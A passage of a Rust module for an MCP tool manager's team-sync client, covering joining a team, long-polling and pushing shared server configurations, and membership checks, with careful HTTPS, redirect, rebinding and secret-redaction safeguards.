//! Toolport Teams client: join a team, pull/push the shared MCP server set, and merge
//! it into the local registry non-destructively.
//!
//! The Teams server (the paid, source-available `conduit-teams` layer) holds only the
//! team's server SET and non-secret config, never a key. So joining a team makes the
//! team's servers appear locally, but each member still vaults every server's secrets
//! into their own OS keychain. "No keys in the cloud" stays true even for Teams.
//!
//! The HTTP calls (join/pull/push) are thin; the value and the risk live in the merge,
//! which is pure and unit-tested below.
use crate::http_client::{RequestHeaderExt as _, ResponseResultExt as _};

use std::collections::{BTreeMap, HashMap, HashSet};

use serde_json::{json, Value};

use crate::registry::{EnvVar, Registry, ServerEntry, TeamConnection};
use crate::usage_report;

/// Reserved keychain slot for the member bearer token (one team connection at a time).
pub const TEAM_TOKEN_SERVER: &str = "__conduit_team__";
pub const TEAM_TOKEN_KEY: &str = "member_token";
pub const HOSTED_TEAMS_URL: &str = "https://teams.toolport.app";

pub fn save_token(token: &str) -> Result<(), String> {
    crate::secrets::set_secret(TEAM_TOKEN_SERVER, TEAM_TOKEN_KEY, token)
}
/// Distinguishes "no token stored" (`Ok(None)`) from a failed vault read
/// (`Err`) so a locked keychain reads as an error, not as signed-out (SBS-789).
pub fn load_token() -> Result<Option<String>, String> {
    crate::secrets::get_secret_result(TEAM_TOKEN_SERVER, TEAM_TOKEN_KEY)
}
pub fn clear_token() -> Result<(), String> {
    crate::secrets::delete_secret(TEAM_TOKEN_SERVER, TEAM_TOKEN_KEY)
}

fn base(server_url: &str) -> String {
    server_url.trim_end_matches('/').to_string()
}

/// Team bearer tokens must not ride over cleartext except to a local dev server.
fn require_secure_team_url(server_url: &str) -> Result<(), String> {
    let lower = server_url.trim().to_ascii_lowercase();
    if lower.starts_with("https://") {
        return Ok(());
    }
    if !lower.starts_with("http://") {
        return Err("team server URL must start with https://".to_string());
    }

    let host = crate::oauth::host_of_url(server_url).unwrap_or_default();
    let loopback = host.eq_ignore_ascii_case("localhost")
        || host.to_ascii_lowercase().ends_with(".localhost")
        || host
            .parse::<std::net::IpAddr>()
            .ok()
            .is_some_and(|ip| match ip {
                std::net::IpAddr::V4(v4) => v4.is_loopback(),
                std::net::IpAddr::V6(v6) => {
                    v6.is_loopback()
                        || v6
                            .to_ipv4_mapped()
                            .map(|v4| v4.is_loopback())
                            .unwrap_or(false)
                }
            });
    if loopback {
        Ok(())
    } else {
        Err(
            "team server URL must use https:// unless it is loopback HTTP for local development"
                .to_string(),
        )
    }
}

/// Public team hosts must not rebind onto the LAN; loopback/LAN team URLs (local
/// `conduit-teams`) still connect. Link-local / cloud-metadata is always refused
/// inside [`crate::http_client::screened_agent`].
///
/// Switching the rebind guard OFF is granting LAN trust, so it needs
/// [`crate::oauth::host_is_definitely_private`], not the negation of
/// [`crate::oauth::host_is_private`]. That is the issue #422 inversion `oauth.rs`
/// documents: `host_is_private` fails CLOSED, returning true for an empty,
/// unresolvable, or mixed-answer host, which is correct for refusing and backwards
/// for granting. Negated, an attacker serving NXDOMAIN for their own name - or a
/// public name whose first lookup merely fails - turned the guard off and let the
/// connection land on RFC1918.
fn block_private_for_team_url(server_url: &str) -> bool {
    block_private_for_team_url_with(server_url, &crate::oauth::resolve_host)
}

/// [`block_private_for_team_url`] with the resolver passed in, so the NXDOMAIN case
/// can be tested without asking whichever DNS the developer is behind (SBS-827).
fn block_private_for_team_url_with(server_url: &str, resolve: crate::oauth::HostResolver) -> bool {
    let host = crate::oauth::host_of_url(server_url).unwrap_or_default();
    !crate::oauth::host_is_definitely_private_with(&host, resolve)
}

/// A ureq agent with a connect + read timeout. The team commands run on the Tauri
/// command thread, so a slow or black-holed team server must not hang the UI: bare
/// `ureq::get/post/put` have no timeout, this does.
///
/// Redirects are refused: a 302 would replay `Authorization: Bearer` to a host of
/// the redirector's choosing (the same control OAuth token POSTs and MCP HTTP use).
fn agent(server_url: &str) -> ureq::Agent {
    agent_with_timeout(server_url, 30)
}

/// A ureq agent with an explicit total timeout. A long-poll config pull needs a client
/// timeout comfortably above the server's `wait` window, so the server (not the client)
/// decides when to return.
fn agent_with_timeout(server_url: &str, secs: u64) -> ureq::Agent {
    let block_private = block_private_for_team_url(server_url);
    let config = crate::http_client::config_builder!()
        .timeout_global(Some(std::time::Duration::from_secs(secs)))
        .max_redirects(0)
        .build();
    crate::http_client::screened_agent(config, block_private, crate::oauth::screen_addrs)
}

/// `300 Multiple Choices` is a redirect too, and excluding it made it read as
/// SUCCESS: `post_usage_day` returned `Ok(true)` without the server having recorded
/// anything, so the caller persisted a receipt and suppressed the retry, and
/// `post_call_events` advanced its cursor past events that were never sent. Silent
/// data loss, not just a missed hop.
/// 305/306 are deprecated but still 3xx-with-Location; 304 stays out because it
/// carries no Location and means "unchanged", not "go elsewhere".
fn is_redirect_status(status: u16) -> bool {
    matches!(status, 300 | 301 | 302 | 303 | 305 | 306 | 307 | 308)
}

/// ureq with `redirects(0)` returns 3xx as a successful response. Treat those as
/// errors so a team API never follows (or silently accepts) a bearer-bearing hop.
fn require_no_redirect(
    resp: ureq::http::Response<ureq::Body>,
) -> Result<ureq::http::Response<ureq::Body>, String> {
    if is_redirect_status(resp.status().as_u16()) {
        Err("team server redirected; Toolport does not follow redirects on team API calls".into())
    } else {
        Ok(resp)
    }
}

// --- HTTP client (ureq) ---

#[derive(Debug)]
pub struct Joined {
    pub team_id: String,
    pub member_token: String,
    pub role: String,
}

/// Outcome of redeeming a code at `/join`.
pub enum JoinResult {
    /// Joined immediately: the token/role are ready to finalize.
    Joined(Joined),
    /// The link requires admin approval. No member/token exists yet; poll `request_token` via
    /// [`poll_join`] until an admin approves or denies.
    Pending { request_token: String },
}

/// Parse a `Joined` from a `/join` (or `/join/status`) response body. Both endpoints return the
/// same `team_id` / `member_token` / `role` shape on success.
fn joined_from(v: &Value) -> Result<Joined, String> {
    let token = v["member_token"].as_str().unwrap_or_default().to_string();
    if token.is_empty() {
        return Err("server did not return a member token".into());
    }
    Ok(Joined {
        team_id: v["team_id"].as_str().unwrap_or_default().to_string(),
        member_token: token,
        role: v["role"].as_str().unwrap_or("member").to_string(),
    })
}

/// Redeem an invite or join-link code. A normal code joins immediately; an approval-gated link
/// returns `Pending` with a token to poll.
pub fn join(
    server_url: &str,
    invite_code: &str,
    member_name: Option<&str>,
) -> Result<JoinResult, String> {
    require_secure_team_url(server_url)?;
    let url = format!("{}/join", base(server_url));
    let body = serde_json::json!({ "invite_code": invite_code, "member_name": member_name, "device_name": device_name() });
    let resp = require_no_redirect(
        agent(server_url)
            .post(&url)
            .send_json(body)
            .retain_status_body()
            .map_err(stringify)?,
    )?;
    let v: Value = resp
        .into_body()
        .with_config()
        .limit(u64::MAX)
        .read_json()
        .map_err(|e| e.to_string())?;
    // An approval-gated link hands back a request token instead of a member token.
    if v["pending"].as_bool().unwrap_or(false) {
        let request_token = v["request_token"].as_str().unwrap_or_default().to_string();
        if request_token.is_empty() {
            return Err("the server marked the join pending but returned no request token".into());
        }
        return Ok(JoinResult::Pending { request_token });
    }
    Ok(JoinResult::Joined(joined_from(&v)?))
}

/// Result of polling a pending join request at `/join/status`.
pub enum JoinPoll {
    /// Still waiting on an admin.
    Pending,
    /// Approved and fully finalized locally (token vaulted, config pulled + merged).
    Connected(MergeOutcome),
    /// An admin denied the request.
    Denied,
    /// The request is gone (expired or the token is wrong); the user should start over.
    Unknown,
}

/// Poll a pending join request. On approval, finalizes the join exactly like a direct connect
/// (vaults the fresh token, pulls + merges the team config) and returns `Connected`.
pub fn poll_join(
    server_url: &str,
    request_token: &str,
    member_name: Option<&str>,
) -> Result<JoinPoll, String> {
    require_secure_team_url(server_url)?;
    let url = format!("{}/join/status", base(server_url));
    let body = serde_json::json!({ "request_token": request_token });
    let resp = require_no_redirect(
        agent(server_url)
            .post(&url)
            .send_json(body)
            .retain_status_body()
            .map_err(stringify)?,
    )?;
    let v: Value = resp
        .into_body()
        .with_config()
        .limit(u64::MAX)
        .read_json()
        .map_err(|e| e.to_string())?;
    match v["status"].as_str().unwrap_or("") {
        "approved" => {
            complete_join(server_url, member_name, joined_from(&v)?).map(JoinPoll::Connected)
        }
        "denied" => Ok(JoinPoll::Denied),
        "pending" => Ok(JoinPoll::Pending),
        _ => Ok(JoinPoll::Unknown),
    }
}

/// Pull the team's current config. `Ok(None)` means unchanged since `last_version`
/// (HTTP 304); `Ok(Some((version, config)))` is the new config.
pub fn pull_config(
    server_url: &str,
    team_id: &str,
    token: &str,
    last_version: i64,
    last_etag: Option<&str>,
    wait_secs: u64,
) -> Result<Option<(i64, Value, Option<String>)>, String> {
    require_secure_team_url(server_url)?;
    let mut url = format!("{}/teams/{}/config", base(server_url), team_id);
    // Long-poll: ask the server to hold the request until the team config view changes (or
    // `wait_secs` elapses), so a dashboard policy edit reaches us in ~1s instead of at the
    // next cycle. Give the client a timeout above the server's window so the server decides
    // when to return; a 304/200 the moment something changes.
    let ag = if wait_secs > 0 {
        url.push_str(&format!("?wait={wait_secs}"));
        agent_with_timeout(server_url, wait_secs + 10)
    } else {
        agent(server_url)
    };
    // Echo the exact ETag the server last gave us. A restricted member's ETag carries a
    // per-member access suffix ("v{n}-m{hash}"), so a reconstructed "v{n}" would never
    // 304 for them; fall back to "v{n}" only before we've ever stored one.
    let etag = last_etag
        .map(str::to_string)
        .unwrap_or_else(|| format!("\"v{last_version}\""));
    let req = ag
        .get(&url)
        .set_header("authorization", &format!("Bearer {token}"))
        .set_header("if-none-match", &etag);
    match req.call().retain_status_body() {
        Ok(resp) => {
            if resp.status().as_u16() == 304 {
                return Ok(None);
            }
            let resp = require_no_redirect(resp)?;
            // Capture the fresh ETag before the body consumes `resp`.
            let new_etag = resp
                .headers()
                .get("etag")
                .and_then(|value| value.to_str().ok())
                .map(str::to_string);
            let v: Value = resp
                .into_body()
                .with_config()
                .limit(u64::MAX)
                .read_json()
                .map_err(|e| e.to_string())?;
            // Guard a malformed-but-200 body: without a real server list we must NOT
            // proceed, since apply_team_config would read the missing list as "the team
            // removed every server" and wipe the user's merged team servers. An empty
            // `servers: []` is legitimate (team genuinely has none); a missing/non-array
            // `servers` is not.
            let config = v.get("config").cloned().unwrap_or(Value::Null);
            if !config.get("servers").map(Value::is_array).unwrap_or(false) {
                return Err("team server returned a config without a server list".into());
            }
            let version = v["version"]
                .as_i64()
                .ok_or("team server returned a config without a version")?;
            Ok(Some((version, config, new_etag)))
        }
        Err(crate::http_client::Error::Status(304, _)) => Ok(None),
        // A team that has never had a config pushed yet returns 404 (no config row on the
        // server). That is "nothing to sync," not a failure: without this, the first
        // pull_config in `connect` errors out and rolls the just-saved member token back, so
        // joining any brand-new team fails outright. The current server serves an empty
        // `{servers:[]}` 200 for this case; this keeps a new client working against an older
        // self-hosted server that still 404s. Mirrors `fetch_me`/`post_usage_day` below,
        // which likewise treat a 404 as "resource/endpoint absent, degrade gracefully."
        Err(crate::http_client::Error::Status(404, _)) => Ok(None),
        Err(e) => Err(stringify(e)),
    }
}

/// Result of the `/me` membership heartbeat.
pub enum MembershipCheck {
    /// Still a member; carries the current (possibly changed) role.
    Active {
        role: String,
        team_name: Option<String>,
        account_linked: Option<bool>,
    },
    /// The server explicitly rejected the token (401/403): the member was removed or
    /// their token revoked. Distinct from a transport error so a mere network blip
    /// never tears down the local team.
    Removed,
    /// The server has no `/me` route (an older self-host build). Fall back to the plain
    /// config-pull behavior so a new client still works against an old server.
    Unsupported,
}

/// Ask the team server who the caller is now. Returns `Removed` only on an explicit
/// 401/403 (the authoritative "you're no longer a member" signal); any transport
/// error is surfaced as `Err` so a flaky network doesn't masquerade as removal.
pub fn fetch_me(server_url: &str, team_id: &str, token: &str) -> Result<MembershipCheck, String> {
    require_secure_team_url(server_url)?;
    let url = format!("{}/teams/{}/me", base(server_url), team_id);
    match agent(server_url)
        .get(&url)
        .set_header("authorization", &format!("Bearer {token}"))
        .call()
        .retain_status_body()
    {
        Ok(resp) => {
            let resp = require_no_redirect(resp)?;
            let v: Value = resp
                .into_body()
                .with_config()
                .limit(u64::MAX)
                .read_json()
                .map_err(|e| e.to_string())?;
            // Fail noisily on a malformed 200 rather than defaulting to "member": a
            // silent default would demote an admin's persisted role on a buggy response.
            let role = v["role"]
                .as_str()
                .ok_or("membership response had no role")?
                .to_string();
            Ok(MembershipCheck::Active {
                role,
                team_name: v["teamName"].as_str().map(str::to_string),
                account_linked: v["accountLinked"].as_bool(),
            })
        }
        Err(crate::http_client::Error::Status(401 | 403, _)) => Ok(MembershipCheck::Removed),
        Err(crate::http_client::Error::Status(404, _)) => Ok(MembershipCheck::Unsupported),
        Err(e) => Err(stringify(e)),
    }
}

/// Entitlements and personal mode are asserted by the authenticated service.
/// An older service keeps the governed flow; never infer ownership from role.
pub fn fetch_account_status(conn: &TeamConnection, token: &str) -> Result<Option<Value>, String> {
    require_secure_team_url(&conn.server_url)?;
    let url = format!(
        "{}/teams/{}/account/status",
        base(&conn.server_url),
        conn.team_id
    );
    match agent(&conn.server_url)
        .get(&url)
        .set_header("authorization", &format!("Bearer {token}"))
        .call()
        .retain_status_body()
    {
        Ok(resp) => {
            let value: Value = require_no_redirect(resp)?
                .into_body()
                .with_config()
                .limit(u64::MAX)
                .read_json()
                .map_err(|e| e.to_string())?;
            if !value["plan"].is_string() || !value["canReceiveConfig"].is_boolean() {
                return Err("Account status response is incomplete".into());
            }
            Ok(Some(value))
        }
        Err(crate::http_client::Error::Status(404, _)) => Ok(None),
        Err(e) => Err(stringify(e)),
    }
}

fn apply_account_status(
    reg: &mut Registry,
    result: Result<Option<Value>, String>,
    was_personal: bool,
) -> Result<(), String> {
    if let Some(t) = &mut reg.team {
        match result {
            Ok(Some(value)) => {
                t.unknown_fields.insert("accountStatus".into(), value);
                t.unknown_fields.remove("accountStatusError");
                t.unknown_fields.remove("accountStatusMissingCount");
            }
            Ok(None) => {
                let count = t
                    .unknown_fields
                    .get("accountStatusMissingCount")
                    .and_then(Value::as_u64)
                    .unwrap_or(0)
                    .saturating_add(1)
                    .min(2);
                t.unknown_fields
                    .insert("accountStatusMissingCount".into(), json!(count));
                if count >= 2 || !was_personal {
                    t.unknown_fields.insert("accountStatus".into(), Value::Null);
                    t.unknown_fields.remove("accountStatusError");
                } else {
                    t.unknown_fields.insert(
                        "accountStatusError".into(),
                        json!("Account status is temporarily unavailable. Retrying sync."),
                    );
                }
            }
            // A legacy device token or a transient service failure must not
            // prevent governed sync or invent a mode transition.
            Err(error) => {
                t.unknown_fields.remove("accountStatusMissingCount");
                t.unknown_fields
                    .insert("accountStatusError".into(), json!(error));
            }
        }
    }
    crate::personal_sync::mode_changed(reg, was_personal)
}

/// A dashboard edit that lands between the preflight GET and PUT must never be overwritten.
/// Keep this message stable and actionable: it is surfaced directly in the Teams UI.
pub(crate) const STALE_PUSH_MESSAGE: &str =
    "The team config changed before this update could be saved. Sync to review the latest settings, then try again; nothing was overwritten.";

/// Fetch the complete current config before an admin replaces its server list. Unlike the
/// sync pull, this request uses the management view and is unconditional: disabled
/// entries, dashboard metadata, policies and future fields must survive publishing.
pub(crate) fn fetch_config_for_update(
    server_url: &str,
    team_id: &str,
    token: &str,
) -> Result<(i64, Value), String> {
    fetch_config_mode(server_url, team_id, token, false)
}
pub(crate) fn fetch_personal_config(
    server_url: &str,
    team_id: &str,
    token: &str,
) -> Result<(i64, Value), String> {
    fetch_config_mode(server_url, team_id, token, true)
}
fn fetch_config_mode(
    server_url: &str,
    team_id: &str,
    token: &str,
    personal: bool,
) -> Result<(i64, Value), String> {
    require_secure_team_url(server_url)?;
    let url = format!("{}/teams/{}/config?manage=1", base(server_url), team_id);
    let mut request = agent(server_url)
        .get(&url)
        .set_header("authorization", &format!("Bearer {token}"));
    if personal {
        request = request.set_header("x-toolport-personal-sync", "1");
    }
    match request.call().retain_status_body() {
        Ok(resp) => {
            let resp = require_no_redirect(resp)?;
            let etag = resp
                .headers()
                .get("etag")
                .and_then(|value| value.to_str().ok())
                .map(str::to_string);
            let v: Value = resp
                .into_body()
                .with_config()
                .limit(u64::MAX)
                .read_json()
                .map_err(|e| e.to_string())?;
            let version = v["version"]
                .as_i64()
                .ok_or("team server returned a config without a version")?;
            let config = v.get("config").cloned().unwrap_or(Value::Null);
            if !config.is_object() || !config.get("servers").map(Value::is_array).unwrap_or(false) {
                return Err("team server returned a config without a server list".into());
            }
            if personal {
                *PERSONAL_ETAG
                    .lock()
                    .unwrap_or_else(std::sync::PoisonError::into_inner) =
                    etag.map(|etag| (format!("{}|{team_id}", base(server_url)), version, etag));
            }
            Ok((version, config))
        }
        // Older self-hosted servers can have no config row until the first push. Version zero
        // is the optimistic-concurrency baseline used by current servers for that empty state.
        Err(crate::http_client::Error::Status(404, _)) => Ok((0, json!({ "servers": [] }))),
        Err(e) => Err(stringify(e)),
    }
}

/// The ETag of the last personal config this process fetched, keyed by service
/// and account, with its version. The background wait asks the service to hold
/// its request until the config no longer matches it.
static PERSONAL_ETAG: std::sync::Mutex<Option<(String, i64, String)>> = std::sync::Mutex::new(None);

/// The ETag to wait on, only while it belongs to the version this machine
/// applied. A fetch whose apply failed must not park the wait on a config this
/// machine does not have.
fn personal_etag(server_url: &str, team_id: &str, applied_version: i64) -> Option<String> {
    let key = format!("{}|{team_id}", base(server_url));
    PERSONAL_ETAG
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner)
        .as_ref()
        .filter(|(k, version, _)| *k == key && *version == applied_version)
        .map(|(_, _, etag)| etag.clone())
}

/// Long poll the personal config. The service holds the request until the config
/// differs from `etag` or `wait_secs` pass, and runs the same device and account
/// checks as a fetch. `Ok(true)` means the config changed, `Ok(false)` that it
/// did not (or that the service has no config yet).
fn wait_personal_config(
    server_url: &str,
    team_id: &str,
    token: &str,
    etag: Option<&str>,
    wait_secs: u64,
) -> Result<bool, String> {
    require_secure_team_url(server_url)?;
    let url = format!(
        "{}/teams/{}/config?manage=1&wait={wait_secs}",
        base(server_url),
        team_id
    );
    let mut request = agent_with_timeout(server_url, wait_secs + 10)
        .get(&url)
        .set_header("authorization", &format!("Bearer {token}"))
        .set_header("x-toolport-personal-sync", "1");
    if let Some(etag) = etag {
        request = request.set_header("if-none-match", etag);
    }
    match request.call().retain_status_body() {
        Ok(resp) if resp.status().as_u16() == 304 => Ok(false),
        Ok(resp) => require_no_redirect(resp).map(|_| true),
        Err(crate::http_client::Error::Status(304 | 404, _)) => Ok(false),
        Err(e) => Err(stringify(e)),
    }
}

/// Replace only `servers` in a fetched config, preserving every other current and future field.
fn replace_server_set(mut config: Value, servers: Value) -> Result<Value, String> {
    if !servers.is_array() {
        return Err("local team export did not contain a server list".into());
    }
    let object = config
        .as_object_mut()
        .ok_or("team server returned a config that was not an object")?;
    object.insert("servers".to_string(), servers);
    Ok(config)
}

fn push_body(config: &Value, base_version: i64) -> Value {
    json!({ "config": config, "base_version": base_version })
}

fn push_status_message(status: u16) -> Option<&'static str> {
    match status {
        409 => Some(STALE_PUSH_MESSAGE),
        _ => None,
    }
}

#[derive(Debug, Clone, serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PushPreview {
    pub base_version: i64,
    pub local_fingerprint: String,
    pub added: Vec<String>,
    pub changed: Vec<String>,
    pub removed: Vec<String>,
    pub definitions: Vec<ShareDefinitionPreview>,
    /// One entry per selected personal server; empty for a whole-set push.
    pub selections: Vec<ShareSelectionPreview>,
}

/// How one selected personal server relates to the Team, and what sharing it will
/// do in the local access context. Both desktop shells render these sentences as-is.
#[derive(Debug, Clone, serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ShareSelectionPreview {
    pub id: String,
    pub name: String,
    /// "New", "Update" or "Already shared".
    pub team_change: String,
    pub team_detail: String,
    /// Other Team definitions with the same display name, which stay separate.
    pub notes: Vec<String>,
    pub local: LocalHandoff,
}

/// What sharing does, or did, to one selected server in the local access context.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub struct LocalHandoff {
    pub id: String,
    pub name: String,
    pub outcome: HandoffOutcome,
    pub message: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub enum HandoffOutcome {
    /// The Team copy replaced the personal server in this profile.
    Switched,
    /// The Team copy was already in use here and stays in use.
    Kept,
    /// The personal server is off in this profile, so nothing switches.
    NotEnabled,
    /// The Team copy needs separate setup; the message says which route is on.
    Attention,
}

/// Display-only allowlist from the export being compared, never the live registry or keychain.
#[derive(Debug, Clone, serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ShareDefinitionPreview {
    pub id: String,
    pub name: String,
    pub change: String,
    pub transport: String,
    pub fields: Vec<SharePreviewField>,
}

#[derive(Debug, Clone, serde::Serialize)]
pub struct SharePreviewField {
    pub label: String,
    pub value: String,
}

fn preview_endpoint(value: &str) -> String {
    let safe = crate::redact_url_userinfo(value);
    let Ok(mut url) = url::Url::parse(&safe) else {
        return "Invalid endpoint (hidden)".to_string();
    };
    if !url
        .query_pairs()
        .any(|(key, value)| crate::registry::arg_looks_secret(&format!("{key}={value}")))
    {
        return safe;
    }
    let pairs: Vec<_> = url
        .query_pairs()
        .map(|(key, value)| {
            let value = if crate::registry::arg_looks_secret(&format!("{key}={value}")) {
                "<redacted>".to_string()
            } else {
                value.into_owned()
            };
            (key.into_owned(), value)
        })
        .collect();
    if !pairs.is_empty() {
        url.query_pairs_mut().clear().extend_pairs(pairs);
    }
    url.to_string()
}

fn share_definition_preview(id: &str, server: &Value, change: &str) -> ShareDefinitionPreview {
    let mut fields = Vec::new();
    let text = |key: &str| server.get(key).and_then(Value::as_str).unwrap_or("");
    let mut add = |label: &str, value: String| {
        if !value.is_empty() {
            fields.push(SharePreviewField {
                label: label.into(),
                value,
            });
        }
    };
    if !text("command").is_empty() {
        add("Command", text("command").to_string());
        let args: Vec<String> = server
            .get("args")
            .and_then(Value::as_array)
            .into_iter()
            .flatten()
            .filter_map(Value::as_str)
            .map(str::to_string)
            .collect();
        let args: Vec<String> = args
            .iter()
            .zip(crate::registry::secret_arg_mask(&args))
            .map(|(arg, secret)| {
                if secret {
                    "<redacted>".into()
                } else {
                    arg.clone()
                }
            })
            .collect();
        // One quoted argument per line preserves boundaries without implying shell evaluation.
        add(
            "Arguments",
            args.iter()
                .map(|arg| serde_json::to_string(arg).unwrap())
                .collect::<Vec<_>>()
                .join("\n"),
        );
        add("Working directory", text("cwd").to_string());
    }
    if !text("url").is_empty() {
        add("Endpoint", preview_endpoint(text("url")));
    }
    let keys: Vec<_> = server
        .get("env")
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
        .filter_map(|env| env.get("key").and_then(Value::as_str))
        .collect();
    add("Environment / credential keys", keys.join(", "));
    let inputs: Vec<_> = server
        .pointer("/launch/inputs")
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
        .filter_map(|input| input.get("key").and_then(Value::as_str))
        .collect();
    add("Local setup inputs", inputs.join(", "));
    if server
        .get("clientCredentials")
        .is_some_and(|v| !v.is_null())
    {
        add(
            "Authentication",
            "Each member supplies their own OAuth client secret locally".into(),
        );
    }
    ShareDefinitionPreview {
        id: id.into(),
        name: preview_name(server, id),
        change: change.into(),
        transport: text("transport").to_string(),
        fields,
    }
}

fn server_index(servers: &Value) -> Result<BTreeMap<String, &Value>, String> {
    let list = servers
        .as_array()
        .ok_or("team server list was not an array")?;
    let mut indexed = BTreeMap::new();
    for server in list {
        let id = server
            .get("id")
            .and_then(Value::as_str)
            .filter(|id| !id.trim().is_empty())
            .ok_or("team server entry had no id")?
            .to_string();
        if indexed.insert(id.clone(), server).is_some() {
            return Err(format!("team server list contained duplicate id '{id}'"));
        }
    }
    Ok(indexed)
}

/// A definition as the Teams service stores it. The service drops fields that could
/// carry a secret value before saving, which includes every `secret` flag and
/// `value`, so env entries and launch inputs come back without them. Comparing in
/// this form keeps a definition the Team already has from looking changed on every
/// share.
fn stored_definition(value: &Value) -> Value {
    match value {
        Value::Object(fields) => Value::Object(
            fields
                .iter()
                .filter(|(key, _)| !matches!(key.as_str(), "secret" | "value"))
                .map(|(key, field)| (key.clone(), stored_definition(field)))
                .collect(),
        ),
        Value::Array(items) => Value::Array(items.iter().map(stored_definition).collect()),
        other => other.clone(),
    }
}

fn same_definition(a: &Value, b: &Value) -> bool {
    stored_definition(a) == stored_definition(b)
}

fn preview_name(server: &Value, id: &str) -> String {
    server
        .get("name")
        .and_then(Value::as_str)
        .filter(|name| !name.trim().is_empty())
        .unwrap_or(id)
        .to_string()
}

fn sort_preview_names(names: &mut [String]) {
    names.sort_by(|a, b| {
        a.to_ascii_lowercase()
            .cmp(&b.to_ascii_lowercase())
            .then_with(|| a.cmp(b))
    });
}

pub(crate) fn build_push_preview(
    base_version: i64,
    remote_servers: &Value,
    local_servers: &Value,
) -> Result<PushPreview, String> {
    let remote = server_index(remote_servers)?;
    let local = server_index(local_servers)?;
    let mut added = Vec::new();
    let mut changed = Vec::new();
    let mut removed = Vec::new();
    let mut definitions = Vec::new();

    for (id, server) in &local {
        match remote.get(id) {
            None => {
                added.push(preview_name(server, id));
                definitions.push(share_definition_preview(id, server, "Added"));
            }
            Some(previous) if !same_definition(previous, server) => {
                changed.push(preview_name(server, id));
                definitions.push(share_definition_preview(id, server, "Changed"));
            }
            Some(_) => {}
        }
    }
    for (id, server) in &remote {
        if !local.contains_key(id) {
            removed.push(preview_name(server, id));
        }
    }
    sort_preview_names(&mut added);
    sort_preview_names(&mut changed);
    sort_preview_names(&mut removed);

    definitions
        .sort_by_key(|definition| (definition.name.to_ascii_lowercase(), definition.id.clone()));
    Ok(PushPreview {
        base_version,
        local_fingerprint: crate::audit::args_hash(local_servers),
        added,
        changed,
        removed,
        definitions,
        selections: Vec::new(),
    })
}

/// A desktop push either publishes directly or waits for dashboard confirmation.
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ConfigProposal {
    pub id: String,
    pub base_version: i64,
    pub confirm_url: String,
}

#[derive(Debug)]
pub enum PushOutcome {
    Published(i64),
    Confirmation(ConfigProposal),
}

impl From<i64> for PushOutcome {
    fn from(version: i64) -> Self {
        Self::Published(version)
    }
}

pub fn validate_confirmation_url(server_url: &str, confirm_url: &str) -> Result<(), String> {
    let server = url::Url::parse(server_url).map_err(|_| "Invalid Teams service URL")?;
    let confirm = url::Url::parse(confirm_url).map_err(|_| "Invalid confirmation URL")?;
    if confirm.scheme() != "https"
        || confirm.host_str() != server.host_str()
        || confirm.port_or_known_default() != server.port_or_known_default()
        || !confirm.username().is_empty()
        || confirm.password().is_some()
    {
        return Err("Confirmation must open on the HTTPS Teams service host.".into());
    }
    Ok(())
}

pub fn open_confirmation(confirm_url: &str) -> Result<(), String> {
    let reg = crate::registry::load()?;
    let team = reg.team.as_ref().ok_or("not connected to a team")?;
    validate_confirmation_url(&team.server_url, confirm_url)?;
    crate::oauth::open_web_url(confirm_url)
}

fn parse_push_response(server_url: &str, status: u16, value: Value) -> Result<PushOutcome, String> {
    if status == 202 {
        let proposal: ConfigProposal = serde_json::from_value(value["proposal"].clone())
            .map_err(|_| "Team server returned an invalid confirmation proposal")?;
        if proposal.id.is_empty() || proposal.id.len() > 128 || proposal.base_version < 0 {
            return Err("Team server returned an invalid confirmation proposal".into());
        }
        validate_confirmation_url(server_url, &proposal.confirm_url)?;
        return Ok(PushOutcome::Confirmation(proposal));
    }
    value["version"]
        .as_i64()
        .map(PushOutcome::Published)
        .ok_or_else(|| "team server did not return a version after push".to_string())
}

pub fn push_config(
    server_url: &str,
    team_id: &str,
    token: &str,
    config: &Value,
    base_version: i64,
) -> Result<PushOutcome, String> {
    push_config_mode(server_url, team_id, token, config, base_version, false)
}
pub(crate) fn push_personal_config(
    server_url: &str,
    team_id: &str,
    token: &str,
    config: &Value,
    base_version: i64,
) -> Result<PushOutcome, String> {
    push_config_mode(server_url, team_id, token, config, base_version, true)
}
fn push_config_mode(
    server_url: &str,
    team_id: &str,
    token: &str,
    config: &Value,
    base_version: i64,
    personal: bool,
) -> Result<PushOutcome, String> {
    require_secure_team_url(server_url)?;
    let url = format!("{}/teams/{}/config", base(server_url), team_id);
    let body = push_body(config, base_version);
    let mut request = agent(server_url)
        .put(&url)
        .set_header("authorization", &format!("Bearer {token}"));
    if personal {
        request = request.set_header("x-toolport-personal-sync", "1");
    }
    let resp = match request.send_json(body).retain_status_body() {
        Ok(resp) => require_no_redirect(resp)?,
        Err(crate::http_client::Error::Status(status, resp)) => {
            if let Some(message) = push_status_message(status) {
                return Err(message.into());
            }
            let body = resp.into_body().read_to_string().unwrap_or_default();
            let not_admin_session = serde_json::from_str::<Value>(&body)
                .ok()
                .and_then(|value| value["error"].as_str().map(str::to_owned))
                .is_some_and(|message| message.contains("not an admin session"));
            if status == 403 && not_admin_session {
                return Err("Finish this in the Teams dashboard".into());
            }
            return Err(format!("server returned {status}: {}", body.trim()));
        }
        Err(e) => return Err(stringify(e)),
    };
    let status = resp.status().as_u16();
    let v: Value = resp
        .into_body()
        .with_config()
        .limit(u64::MAX)
        .read_json()
        .map_err(|e| e.to_string())?;
    parse_push_response(server_url, status, v)
}

/// Report one UTC day's usage rollup (counts + estimates only, see `usage_report`).
/// `Ok(true)` means the server recorded it; `Ok(false)` means the server predates the
/// usage endpoint (404), mirroring `MembershipCheck::Unsupported` so a new client
/// still works against an old self-hosted server.
fn post_usage_day(
    server_url: &str,
    team_id: &str,
    token: &str,
    day: &str,
    rows: Vec<Value>,
    instructions_status: Option<&Value>,
    policy_status: Option<&Value>,
) -> Result<bool, String> {
    require_secure_team_url(server_url)?;
    let url = format!("{}/teams/{}/usage", base(server_url), team_id);
    let mut body = json!({ "day": day, "rows": rows });
